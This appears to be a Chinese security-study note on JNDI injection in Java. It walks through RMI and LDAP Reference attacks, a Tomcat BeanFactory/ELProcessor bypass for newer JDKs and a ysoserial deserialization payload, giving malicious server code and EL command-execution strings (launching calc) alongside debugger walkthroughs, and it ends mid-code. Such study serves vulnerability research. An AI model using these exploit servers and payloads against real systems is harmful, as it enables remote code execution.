---
title: "JNDI注入"
slug: fzw4bnfw8mllhe9n
doc_id: 264426468
category: "漏洞研究"
path: "漏洞研究 / 组件 / JNDI"
created: 2026-04-05 04:16
updated: 2026-04-06 09:09
words: 28761
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/fzw4bnfw8mllhe9n
---
JNDI学习

建议内容多的，没接触过的，原理类的东西跟着官方文档学习更好一点

JNDI官方文档地址：[https://docs.oracle.com/javase/tutorial/jndi/overview/index.html](https://docs.oracle.com/javase/tutorial/jndi/overview/index.html)

## 什么是JNDI
在学习JNDI之前，我们需要知道什么是JNDI？它的作用是什么？

**什么是JNDI？**

<font style="color:rgb(80, 80, 92);">JNDI 全称为</font><font style="color:rgb(80, 80, 92);"> </font>**<font style="color:rgb(80, 80, 92);">Java Naming and Directory Interface</font>**<font style="color:rgb(80, 80, 92);">，即 Java 名称与目录接口。也就是一个名字对应一个 Java 对象。</font>

<font style="color:rgb(80, 80, 92);">也就是一个字符串对应一个对象。</font>

**<font style="color:rgb(80, 80, 92);">JNDI的作用是什么？</font>**

<font style="color:rgb(0, 0, 0);">JNDI 包含在 Java SE 平台中。要使用 JNDI，您必须拥有 JNDI 类以及一个或多个服务提供程序。JDK 包含以下命名/目录服务的服务提供程序：</font>

+ <font style="color:rgb(0, 0, 0);">轻量级目录访问协议（LDAP）</font>
+ <font style="color:rgb(0, 0, 0);">通用对象请求代理架构 (CORBA) 通用对象服务 (COS) 名称服务</font>
+ <font style="color:rgb(0, 0, 0);">Java远程方法调用（RMI）注册表</font>
+ <font style="color:rgb(0, 0, 0);">域名服务（DNS）</font>

## JNDI代码学习
JNDI主要分为五个部分，一个主包和四种服务对应的包

+ [<font style="color:rgb(9, 86, 157);">javax.naming</font>](https://docs.oracle.com/javase/tutorial/jndi/overview/naming.html)
+ [<font style="color:rgb(9, 86, 157);">javax.naming.directory</font>](https://docs.oracle.com/javase/tutorial/jndi/overview/dir.html)
+ [<font style="color:rgb(9, 86, 157);">javax.naming.ldap</font>](https://docs.oracle.com/javase/tutorial/jndi/overview/dir.html)
+ [<font style="color:rgb(9, 86, 157);">javax.naming.event</font>](https://docs.oracle.com/javase/tutorial/jndi/overview/event.html)
+ [<font style="color:rgb(9, 86, 157);">javax.naming.spi</font>](https://docs.oracle.com/javase/tutorial/jndi/overview/event.html)

<font style="color:rgb(80, 80, 92);">其中最重要的是 </font>`<font style="color:rgb(83, 83, 96);">javax.naming</font>`<font style="color:rgb(80, 80, 92);"> 包，包含了访问目录服务所需的类和接口，比如 Context、Bindings、References、lookup 等。 以上述打印机服务为例，通过 JNDI 接口，用户可以透明地调用远程打印服务。</font>

<font style="color:rgb(80, 80, 92);">Jndi 在对不同服务进行调用的时候，会去调用 xxxContext 这个类，比如调用 RMI 服务的时候就是调的 RegistryContext，这一点是很重要的，记住了这一点对于 JNDI 这里的漏洞理解非常有益。</font>

<font style="color:rgb(80, 80, 92);">一般的应用也就是先 </font>`<font style="color:rgb(83, 83, 96);">new InitialContext()</font>`<font style="color:rgb(80, 80, 92);">，再调用 API 即可，下面我们先看一个 JNDI 结合 RMI 的代码实例。</font>

<font style="color:rgb(80, 80, 92);"></font>

# <font style="color:rgb(80, 80, 92);">JDNI利用</font>
## jndi结合RMI
RemoteObj和实现类和RMI中的是一样的，这里就不贴出来了

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775364209438-f45ff55a-c7a4-4839-99e7-c096c63e8306.png)

**JndiRmiServer**

```java
package moon5.fun.deser.JNDI.RmiServer;


import javax.naming.InitialContext;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class JndiRmiServer {
    public static void main(String[] args) throws Exception {
        InitialContext context = new InitialContext();
        Registry registry = LocateRegistry.createRegistry(1099);
        context.rebind("rmi://127.0.0.1/remoteObj", new RemoteObjImpl());
    }
}

```

**JndiRmiClient**

```java
package moon5.fun.deser.JNDI.RmiClient;

import moon5.fun.deser.JNDI.RemoteObj;

import javax.naming.InitialContext;

public class JndiRmiClient {
    public static void main(String[] args) throws Exception {
        InitialContext context = new InitialContext();
        RemoteObj remoteObj = (RemoteObj) context.lookup("rmi://127.0.0.1:1099/remoteObj");
        System.out.println(remoteObj.sayHello("moon"));
    }
}

```

## RMI原生漏洞
在上面的学习过程中，我们知道jndi有个作用是远程方法调用RMI注册表，这里的api虽然是jndi的naming包中，但是实际调用的还是RMI库中原生的lookup方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775365396548-065f12b0-83e6-44d4-aa76-882663e969ed.png)

下面我们通过断点分析去证明一下

断点<font style="color:rgb(80, 80, 92);">下一个在 </font>`<font style="color:rgb(83, 83, 96);">InitialContext.java</font>`<font style="color:rgb(80, 80, 92);"> 的 </font>`<font style="color:rgb(83, 83, 96);">lookup()</font>`<font style="color:rgb(80, 80, 92);"> 方法这里即可</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775365482435-8efcdcb3-29de-40e7-9996-e3630170650b.png)

开始调试，里面又套了一个lookup方法，跳进去

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775365560823-b79c57a5-ceb1-47c4-8e32-63e2598b5af0.png)

继续跟进这里面的lookup方法

<font style="color:rgb(80, 80, 92);">进去之后发现这个类是 </font>`<font style="color:rgb(83, 83, 96);">RegistryContext</font>`<font style="color:rgb(80, 80, 92);">，也就是 RMI 对应 </font>`<font style="color:rgb(83, 83, 96);">lookup()</font>`<font style="color:rgb(80, 80, 92);"> 方法的类，至此，可以基本说明</font>**<font style="color:rgb(80, 80, 92);">JNDI 调用 RMI 服务的时候，虽然 API 是 JNDI 的，但是还是去调用了原生的 RMI 服务。</font>**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775365617911-68b1e705-0a05-4dfd-9574-5fdee725b686.png)

总结一下，jndi和RMI结合的话，RMI有的漏洞jndi也会触发，但不是jndi传统意义上的漏洞



## Normal jndi
jndi注入漏洞，无论你调用的是jndi的哪个服务，都会存在这个问题

原理是RMI 服务端不直接绑定一个对象，而是通过new 一个Refernce类，然后再rebind调用

```java
public class JndiRmiServer {
    public static void main(String[] args) throws Exception {
        InitialContext context = new InitialContext();
        Registry registry = LocateRegistry.createRegistry(1099);
//        context.rebind("rmi://127.0.0.1/remoteObj", new RemoteObjImpl());
        Reference reference = new Reference("Calc", "Calc", "http://127.0.0.1:7777/");
        context.rebind("rmi://127.0.0.1:1099/remoteObj", reference);
    }
}
```

这里我们简单介绍一下Reference类的构造函数

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775367803868-71bf36fd-7aa4-49d8-8393-1b1bf9e50652.png)

<font style="color:rgb(80, 80, 92);">第一个参数是类名，第二个参数是 factory，我觉得 factory 是 Jndi 很好的一个表示，我们可以通过这一个 factory 来代表一个类；第三个参数为地址，这个简单。</font>

### 攻击方法
这个调用很像URLClassLoader，<font style="color:rgb(80, 80, 92);">我们在 URLClassLoader 这个获取的方法里面添加恶意类就可以了，比如我这里是 Calc.exe 这个恶意命令调用</font>

```java
public class Calc {
    public Calc() throws Exception {
        Runtime.getRuntime().exec("Calc");
    }
}
```

编译成class文件，通过python起一个http服务器，然后运行客户端和服务端即可

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775367079792-eb2c8eac-c73a-48b2-a2ae-539fc97f0c88.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775367135835-01354692-a6ee-4e6f-aefd-78c69a625605.png)

### 原理分析
接下来我们通过断点调试分析一个漏洞是怎么产生

我们将断点打在Client的lookup方法调用这个，来看一下lookup方法的调用流程，分析是怎么触发恶意类，然后进行命令执行的

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775367266136-79acd218-4df7-4295-8566-2ec193f11f44.png)

F7跟进，直到进入RMI的原生类RegistryContext中的lookup方法![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775367349199-b165c945-24fd-4a2f-b214-0c1ded503efd.png)

进行往下走，可以看到这里获取到了一个`<font style="color:rgb(83, 83, 96);">ReferenceWrapper_Stub</font>`<font style="color:rgb(80, 80, 92);"> </font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775367544710-23bbe232-a136-472a-aa85-41525219ee9d.png)

进入到decodeObject方法中

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775367574355-4afef045-c3e3-4045-9218-2244c0acbfcc.png)

跟进getObjectInstance方法，推测是一个初始化方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775367678950-5e8de169-7e1a-4980-86a1-292bf6767cc6.png)

往下走，这里将refInfo强转成了Reference

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775367946721-f06494f2-e743-445e-8935-810b73f59433.png)

我们看一下refInfo里面有什么

可以看到，就是我们初始化时的一些信息

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775367963523-c777e739-17f9-4905-8ec3-a79cb2b53936.png)

<font style="color:rgb(80, 80, 92);">继续往下走，是关于 ref 的，意思是如果 reference 当中定义了 factory，就通过 </font>`<font style="color:rgb(83, 83, 96);">getObjectFactoryFromReference()</font>`<font style="color:rgb(80, 80, 92);"> 方法来调用 reference 当中的 factory。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775368064984-2c91a6fd-fd39-494c-a04f-b7fc4ae290ef.png)

进入这个方法，获取到了这个factory

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775368202592-925f0f8a-9553-4503-88dd-e7ee4750cdbd.png)

这里会通过loadClass去加载恶意类

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775368256455-74e880d0-e828-4edd-bbcf-5b68c801d130.png)

继续往下走，获取到了codebase，也就是地址信息，并再次进行动态类加载

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775368436247-0d317e68-c3bc-4915-9c7d-d7c66f3cd4a2.png)

获取到恶意类

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775368484914-9f0cbb39-d0ea-4571-9be0-0ba40fc3e0c9.png)

最后再通过newInstance执行代码

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775368578140-fc4e196c-fed5-4ddd-b33a-a60610c4c135.png)

总结一下还是很简单的，客户端进行了lookup方法调用，然后服务端中的Reference通过URLClassLoader进行动态类加载来加载远程服务器上的恶意类，最后达到命令执行

<font style="color:rgb(80, 80, 92);">这个漏洞在 jdk8u121 当中被修复，也就是 </font>`<font style="color:rgb(83, 83, 96);">lookup()</font>`<font style="color:rgb(80, 80, 92);"> 方法只可以对本地进行 </font>`<font style="color:rgb(83, 83, 96);">lookup()</font>`<font style="color:rgb(80, 80, 92);"> 方法的调用。</font>

<font style="color:rgb(80, 80, 92);"></font>

## <font style="color:rgb(80, 80, 92);">jndi结合ldap</font>
### LDAP介绍
+ <font style="color:rgb(80, 80, 92);">ldap 是一种协议，并不是 Java 独有的。</font>

<font style="color:rgb(80, 80, 92);">LDAP 既是一类服务，也是一种协议，定义在</font><font style="color:rgb(80, 80, 92);"> </font>[<font style="color:rgb(80, 80, 92);">RFC2251</font>](http://www.ietf.org/rfc/rfc2251.txt)<font style="color:rgb(80, 80, 92);">(</font>[<font style="color:rgb(80, 80, 92);">RFC4511</font>](https://datatracker.ietf.org/doc/rfc4511/)<font style="color:rgb(80, 80, 92);">) 中，是早期 X.500 DAP (目录访问协议) 的一个子集，因此有时也被称为</font><font style="color:rgb(80, 80, 92);"> </font>**<font style="color:rgb(80, 80, 92);">X.500-lite</font>**<font style="color:rgb(80, 80, 92);">。</font>

<font style="color:rgb(80, 80, 92);">LDAP Directory 作为一种目录服务，主要用于带有条件限制的对象查询和搜索。目录服务作为一种特殊的数据库，用来保存描述性的、基于属性的详细信息。和传统数据库相比，最大的不同在于目录服务中数据的组织方式，它是一种有层次的树形结构，因此它有优异的读性能，但写性能较差，并且没有事务处理、回滚等复杂功能，不适于存储修改频繁的数据。</font>

<font style="color:rgb(80, 80, 92);">LDAP 的请求和响应是 </font>**<font style="color:rgb(80, 80, 92);">ASN.1</font>**<font style="color:rgb(80, 80, 92);"> 格式，使用二进制的 BER 编码，操作类型(Operation)包括 Bind/Unbind、Search、Modify、Add、Delete、Compare 等等，除了这些常规的增删改查操作，同时也包含一些拓展的操作类型和异步通知事件。</font>

### <font style="color:rgb(80, 80, 92);">漏洞利用</font>
起一个LDAP服务，需要先导入依赖

```java
<dependency>  
 <groupId>com.unboundid</groupId>  
 <artifactId>unboundid-ldapsdk</artifactId>  
 <version>3.2.1</version>  
 <scope>test</scope>  
</dependency>
```

服务端

```java
package moon5.fun.deser.JNDI.LDAP;

import com.unboundid.ldap.listener.InMemoryDirectoryServer;
import com.unboundid.ldap.listener.InMemoryDirectoryServerConfig;
import com.unboundid.ldap.listener.InMemoryListenerConfig;
import com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult;
import com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor;
import com.unboundid.ldap.sdk.Entry;
import com.unboundid.ldap.sdk.LDAPException;
import com.unboundid.ldap.sdk.LDAPResult;
import com.unboundid.ldap.sdk.ResultCode;
import javax.net.ServerSocketFactory;
import javax.net.SocketFactory;
import javax.net.ssl.SSLSocketFactory;
import java.net.InetAddress;
import java.net.MalformedURLException;
import java.net.URL;

public class LdapServer {
    private static final String LDAP_BASE = "dc=example,dc=com";
    public static void main (String[] args) {
        String url = "http://127.0.0.1:8000/#EvilObject";
        int port = 1234;
        try {
            InMemoryDirectoryServerConfig config = new InMemoryDirectoryServerConfig(LDAP_BASE);
            config.setListenerConfigs(new InMemoryListenerConfig(
                    "listen",
                    InetAddress.getByName("0.0.0.0"),
                    port,
                    ServerSocketFactory.getDefault(),
                    SocketFactory.getDefault(),
                    (SSLSocketFactory) SSLSocketFactory.getDefault()));

            config.addInMemoryOperationInterceptor(new OperationInterceptor(new URL(url)));
            InMemoryDirectoryServer ds = new InMemoryDirectoryServer(config);
            System.out.println("Listening on 0.0.0.0:" + port);
            ds.startListening();
        }
        catch ( Exception e ) {
            e.printStackTrace();
        }
    }
    private static class OperationInterceptor extends InMemoryOperationInterceptor {
        private URL codebase;
        /**
         * */ public OperationInterceptor ( URL cb ) {
            this.codebase = cb;
        }
        /**
         * {@inheritDoc}
         * * @see com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor#processSearchResult(com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult)
         */ @Override
        public void processSearchResult ( InMemoryInterceptedSearchResult result ) {
            String base = result.getRequest().getBaseDN();
            Entry e = new Entry(base);
            try {
                sendResult(result, base, e);
            }
            catch ( Exception e1 ) {
                e1.printStackTrace();
            }
        }
        protected void sendResult ( InMemoryInterceptedSearchResult result, String base, Entry e ) throws LDAPException, MalformedURLException {
            URL turl = new URL(this.codebase, this.codebase.getRef().replace('.', '/').concat(".class"));
            System.out.println("Send LDAP reference result for " + base + " redirecting to " + turl);
            e.addAttribute("javaClassName", "Exploit");
            String cbstring = this.codebase.toString();
            int refPos = cbstring.indexOf('#');
            if ( refPos > 0 ) {
                cbstring = cbstring.substring(0, refPos);
            }
            e.addAttribute("javaCodeBase", cbstring);
            e.addAttribute("objectClass", "javaNamingReference");
            e.addAttribute("javaFactory", this.codebase.getRef());
            result.sendSearchEntry(e);
            result.setResult(new LDAPResult(0, ResultCode.SUCCESS));
        }

    }
}
```

客户端

```java
package moon5.fun.deser.JNDI.LDAP;

import moon5.fun.deser.JNDI.RemoteObj;

import javax.naming.InitialContext;

public class JndiLdapClient {
    public static void main(String[] args) throws Exception {
        InitialContext context = new InitialContext();
        RemoteObj remoteObj = (RemoteObj) context.lookup("ldap://127.0.0.1:1234/remoteObj");
        System.out.println(remoteObj.sayHello("moon"));
    }
}

```

起一个http服务，url是http服务的地址，EvilObject是要加载的恶意类类名

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775371489890-e2082006-b011-4d08-924c-ba9ce61bb6f1.png)

启动服务端和客户端

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775371749094-9ab1672f-e1e0-4aff-aaf7-e5a6210dbb66.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775371738032-799756e4-5ed2-4b74-8b31-486631f204fa.png)

+ <font style="color:rgb(80, 80, 92);">这个攻击就还是我们之前说的 Reference</font>

<font style="color:rgb(80, 80, 92);">注意一点就是，LDAP+Reference的技巧远程加载Factory类不受RMI+Reference中的com.sun.jndi.rmi.object.trustURLCodebase、com.sun.jndi.cosnaming.object.trustURLCodebase等属性的限制，所以适用范围更广。但在JDK 8u191、7u201、6u211之后，com.sun.jndi.ldap.object.trustURLCodebase属性的默认值被设置为false，对LDAP Reference远程工厂类的加载增加了限制。</font>

<font style="color:rgb(80, 80, 92);">所以，当JDK版本介于8u191、7u201、6u211与6u141、7u131、8u121之间时，我们就可以利用LDAP+Reference的技巧来进行JNDI注入的利用。</font>

<font style="color:rgb(80, 80, 92);">因此，这种利用方式的前提条件就是目标环境的JDK版本在JDK8u191、7u201、6u211以下。</font>

<font style="color:rgb(80, 80, 92);"></font>

# <font style="color:rgb(80, 80, 92);">高版本JDK绕过</font>
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775455844154-fa80d57a-c0f6-4bbe-8630-64ab111b3930.png)

## jdk>=8u191绕过方式
### 利用本地恶意Class触发RCE
<font style="color:rgb(80, 80, 92);">简单地说，就是要服务端本地 ClassPath 中存在恶意 Factory 类可被利用来作为 Reference Factory 进行攻击利用。该恶意 Factory 类必须实现</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">javax.naming.spi.ObjectFactory</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">接口，实现该接口的 getObjectInstance() 方法。</font>

<font style="color:rgb(80, 80, 92);">大佬找到的是这个 </font>`<font style="color:rgb(83, 83, 96);">org.apache.naming.factory.BeanFactory</font>`<font style="color:rgb(80, 80, 92);"> 类，其满足上述条件并存在于 Tomcat8 依赖包中，应用广泛。该类的 </font>`<font style="color:rgb(83, 83, 96);">getObjectInstance()</font>`<font style="color:rgb(80, 80, 92);"> 函数中会通过反射的方式实例化 Reference 所指向的任意 Bean Class(Bean Class 就类似于我们之前说的那个 CommonsBeanUtils 这种)，并且会调用 setter 方法为所有的属性赋值。而该 Bean Class 的类名、属性、属性值，全都来自于 Reference 对象，均是攻击者可控的。</font>

<font style="color:rgb(80, 80, 92);">它允许通过 JNDI Reference 对象动态地调用任意 Java 类的 setter 方法。</font>

---

<font style="color:rgb(80, 80, 92);">具体依赖 Tomcat 中的 jar 包为：catalina.jar、el-api.jar、jasper-el.jar。</font>

将需要的jar包导入到项目中

```java
<dependency>
    <groupId>org.apache.tomcat</groupId>
    <artifactId>tomcat-catalina</artifactId>
    <version>8.5.31</version>
    <scope>compile</scope>
</dependency>
<dependency>
    <groupId>javax.el</groupId>
    <artifactId>javax.el-api</artifactId>
    <version>3.0.1-b01</version>
    <scope>compile</scope>
</dependency>
<dependency>
    <groupId>org.apache.tomcat</groupId>
    <artifactId>tomcat-jasper</artifactId>
    <version>8.5.31</version>
    <scope>compile</scope>
</dependency>
<dependency>
    <groupId>org.apache.tomcat</groupId>
    <artifactId>tomcat-dbcp</artifactId>
    <version>8.5.31</version>
    <scope>compile</scope>
</dependency>
<dependency>
    <groupId>org.glassfish</groupId>
    <artifactId>javax.el</artifactId>
    <version>3.0.1-b11</version>
    <scope>compile</scope>
</dependency>
<dependency>
    <groupId>com.unboundid</groupId>
    <artifactId>unboundid-ldapsdk</artifactId>
    <version>3.2.1</version>
</dependency>
```

**设置恶意服务端**

首先启用RMI注册中心

```java
Registry registry = LocateRegistry.createRegistry(1099);
```

构造一个恶意的ResourceRef对象，用于指定JNDI资源，通过ResourceRef去查找工厂类

它允许指定一个目标类（type），以及一个工厂类（factory）和工厂位置（factoryLocation）。

```java
        ResourceRef ref = new ResourceRef(
                "javax.el.ELProcessor", // type: 目标类。这里指定为 ELProcessor
                null, "", "",         // 无效参数，ResourceRef构造函数需要
                true,                 // true: 是否是单例
                "org.apache.naming.factory.BeanFactory", // factory: 工厂类。这里指定为 Tomcat 的 BeanFactory
                null                  // factoryLocation: 工厂类的Codebase。这里设为null，因为它会通过Tomcat的类加载器找到BeanFactory
        );
```

之后通过BeanFactory的getObjectInstance方法反射调用目标类的setter方法，将x的属性值设置为eval，从而去调用ELProcessor中的eval方法

```java
ref.add(new StringRefAddr("forceString", "x=eval"));
```

构造EL表达式，用于Java shell命令执行

```java
 ref.add(new StringRefAddr("x", "\"\".getClass().forName(\"javax.script.ScriptEngineManager\")" +  
                ".newInstance().getEngineByName(\"JavaScript\")" +  
                ".eval(\"new java.lang.ProcessBuilder['(java.lang.String[])'](['calc']).start()\")"));  
```

这个表达式等价于

```java
new javax.script.ScriptEngineManager().newInstance().getEngineByName("JavaScript").eval("new java.lang.ProcessBuilder(new java.lang.String[]{\"calc\"}).start()")
```

通过这个表达式获取JavaScript脚本引擎，使用该引擎的eval方法执行一个JS字符串，JS字符串内部通过ProcessBuilder来执行calc

这里我们也也可以直接给x赋值一个java代码片段，ELProcessor 在某些（通常是默认或宽松的）配置下可以直接执行这些代码片段

```java
ref.add(new StringRefAddr("x", "Runtime.getRuntime().exec('calc')"));
```



最后我们将该Reference绑定到RMI注册中，由于RMI Registry只能绑定实现java.rmi.Remote接口的实例，所以我们需要用ReferenceWrapper来包装

```java
ReferenceWrapper referenceWrapper = new ReferenceWrapper(ref);
registry.bind("Object", referenceWrapper);
```

也可以调用rebind方法， 并且可以利用JNDI去调用，这样就不需要用ReferenceWrapper去包装

```java
context.rebind("rmi://127.0.0.1:1099/Object", ref);
```

**完整代码**

```java
package moon5.fun.deser.JNDI.HightJava;

import com.sun.jndi.rmi.registry.ReferenceWrapper;
import org.apache.naming.ResourceRef;

import javax.naming.InitialContext;
import javax.naming.StringRefAddr;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;




public class JndiBypassHighJava1  {
    public static void main(String[] args) throws Exception {
        Registry registry = LocateRegistry.createRegistry(1099);
//        // 实例化Reference，指定目标类为javax.el.ELProcessor，工厂类为org.apache.naming.factory.BeanFactory
//        ResourceRef ref = new ResourceRef("javax.el.ELProcessor",
//                null, "", "", true,
//                "org.apache.naming.factory.BeanFactory", null);
//        ref.add(new StringRefAddr("forceString", "x=eval"));
//        ref.add(new StringRefAddr("x", "\"\".getClass().forName(\"javax.script.ScriptEngineManager\")" +
//                ".newInstance().getEngineByName(\"JavaScript\")" +
//                ".eval(\"new java.lang.ProcessBuilder['(java.lang.String[])'](['calc']).start()\")"));
//        ReferenceWrapper referenceWrapper = new ReferenceWrapper(ref);
//        registry.bind("Object", referenceWrapper);
        InitialContext context = new InitialContext();

        ResourceRef ref = new ResourceRef("javax.el.ELProcessor",
                null, "", "", true,
                "org.apache.naming.factory.BeanFactory", null);
        ref.add(new StringRefAddr("forceString", "x=eval"));
        ref.add(new StringRefAddr("x", "Runtime.getRuntime().exec('calc')"));
        context.bind("rmi://127.0.0.1:1099/Object", ref);
    }
}

```

---

**JNDI客户端**

```java

package moon5.fun.deser.JNDI.HightJava;

import javax.naming.InitialContext;

public class JndiBypassHighJavaClient {
    public static void main(String[] args) throws Exception {
        InitialContext context = new InitialContext();
        context.lookup("rmi//127.0.0.1:1099/Object");
    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775444769682-43652f5f-c09a-4d23-97aa-d53edfd4c307.png)

---

下面我们开始调试分析，看看漏洞是怎么触发的

开始调试客户端，<font style="color:rgb(80, 80, 92);">直接到 </font>`<font style="color:rgb(83, 83, 96);">RegistryContext</font>`<font style="color:rgb(80, 80, 92);"> 这个类的 </font>`<font style="color:rgb(83, 83, 96);">decodeObject()</font>`<font style="color:rgb(80, 80, 92);"> 方法当中，这个方法当中调用了 </font>`<font style="color:rgb(83, 83, 96);">getObjectInstance()</font>`

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775449367682-0e41e2de-0c81-452e-85a0-2e6e7dfa6599.png)

跟进，跳到getObjectFactoryFromReference方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775449463082-6cf947d7-2117-478e-9c24-68d566f9a332.png)

通过loadClass加载我们传入的BeanFactory类

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775449546807-c531e0e2-8945-4912-8c11-7cf33b52b46f.png)

<font style="color:rgb(80, 80, 92);">然后新建该类实例并将其转换成 </font>`<font style="color:rgb(83, 83, 96);">ObjectFactory</font>`<font style="color:rgb(80, 80, 92);"> 类型，也就是说，</font>**<font style="color:rgb(80, 80, 92);">我们传入的 Factory 类必须实现 ObjectFactory 接口类、而 </font>**`**<font style="color:rgb(83, 83, 96);">org.apache.naming.factory.BeanFactory</font>**`**<font style="color:rgb(80, 80, 92);"> 正好满足这一点</font>**<font style="color:rgb(80, 80, 92);">：</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775449603847-690ffa56-b85f-4681-8e70-b06d5dc72184.png)

继续往下走，跟进getObjectInstance方法，看看是怎么给BeanFactory初始化的

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775449722596-96352086-39c2-45d7-8398-e4993ae8df13.png)

首先会判断obj参数是否是ResourceRef类实例，然后转换成Reference实例，**<font style="color:rgb(80, 80, 92);">这就是为什么我们在恶意 RMI 服务端中构造 Reference 类实例的时候必须要用 Reference 类的子类 ResourceRef 类来创建实例</font>**<font style="color:rgb(80, 80, 92);">：</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775449872371-03c26db8-72b6-4f8a-b50b-ca61698af3db.png)

执行loadClass方法获取我们的目标类javax.el.ELProcessor

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775449975386-27329a89-a191-4633-b43a-9a23f3e76cb9.png)

实例化Bean类，并获取forceString类型的内容，也就是我们构造的x=eval

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775450157553-18cac855-a0a9-4e40-9955-9247bed7ebf8.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775450167158-bc6b4e0d-53aa-4b8c-82bc-dffeb1d3a3ac.png)

这里会查找forceString的内容是否包含=，如果不存在则调用属性默认的setter方法，如果存在就取键值，键是属性名，值是其对应的setter方法的方法名。

<font style="color:rgb(80, 80, 92);">如此，</font>**<font style="color:rgb(80, 80, 92);">之前设置的 </font>**`**<font style="color:rgb(83, 83, 96);">forceString</font>**`**<font style="color:rgb(80, 80, 92);"> 的值就可以强制将 x 属性的 setter 方法转换为调用我们指定的 eval() 方法了，这是 </font>**`**<font style="color:rgb(83, 83, 96);">BeanFactory</font>**`**<font style="color:rgb(80, 80, 92);"> 类能进行利用的关键点！</font>**<font style="color:rgb(80, 80, 92);">之后，就是获取 beanClass 即 </font>`<font style="color:rgb(83, 83, 96);">javax.el.ELProcessor</font>`<font style="color:rgb(80, 80, 92);"> 类的 eval() 方法并和 x 属性一同缓存到 forced 这个 HashMap 中：</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775450540384-e5d51d9e-44c1-4a8c-b33c-837b08a03151.png)

接下来通过多个do while语句获取ResourceRef实例addr属性的元素

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775450791384-bf64021d-226e-44c7-b6c2-59319eff342f.png)<font style="color:rgb(80, 80, 92);">当获取到 addrType 为 x 的元素时退出当前所有循环，然后调用 </font>`<font style="color:rgb(83, 83, 96);">getContent()</font>`<font style="color:rgb(80, 80, 92);"> 方法来获取x属性对应的 contents 即恶意表达式。这里就是恶意 RMI 服务端中 ResourceRef 类实例添加的第二个元素：</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775450861878-6881c8d4-b9ba-4476-9ad2-2b7bc32883ec.png)

获取到x对应的表达式后，从缓存中取出ElProcessor类的eval方法，再通过反射来执行表达式

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775450989955-99cdf9d4-44b7-4b57-bf73-e13685b289f5.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775451028363-8ecef50b-ed74-499f-8fe9-4d8ba4ce6e35.png)

这样就绕过了trustURLCodebase的检测，因为利用的是本地恶意Class，不会去加载远程恶意类，所以轮不到trustURLCodebase检测

### 利用LDAP返回序列化数据触发RCE
<font style="color:rgb(80, 80, 92);">LDAP 服务端除了支持 JNDI Reference 这种利用方式外，还支持直接返回一个序列化的对象。如果 Java 对象的 javaSerializedData 属性值不为空，则客户端的 </font>`<font style="color:rgb(83, 83, 96);">obj.decodeObject()</font>`<font style="color:rgb(80, 80, 92);"> 方法就会对这个字段的内容进行反序列化。此时，如果服务端 ClassPath 中存在反序列化多功能利用 Gadget 如 CommonsCollections 库，那么就可以结合该 Gadget 实现反序列化漏洞攻击。</font>

<font style="color:rgb(80, 80, 92);">这也就是平常 JNDI 漏洞存在最多的形式，通过与其他链子结合，比如当时 2022 蓝帽杯，好像有道题目就是 fastjson 绕过高版本 jdk 攻击。</font>

<font style="color:rgb(80, 80, 92);"></font>

<font style="color:rgb(80, 80, 92);">通过yso工具生成一条cc6的Gadget，并进行base64编码</font>

```java
java -jar ysoserial-all.jar CommonsCollections6 calc | base64
```

创建恶意LDAP服务器<font style="color:rgb(80, 80, 92);">，主要是在 javaSerializedData 字段内填入刚刚生成的反序列化 payload 数据：</font>

```java
package moon5.fun.deser.JNDI.HightJava;

import com.unboundid.ldap.listener.InMemoryDirectoryServer;
import com.unboundid.ldap.listener.InMemoryDirectoryServerConfig;
import com.unboundid.ldap.listener.InMemoryListenerConfig;
import com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult;
import com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor;
import com.unboundid.ldap.sdk.Entry;
import com.unboundid.ldap.sdk.LDAPException;
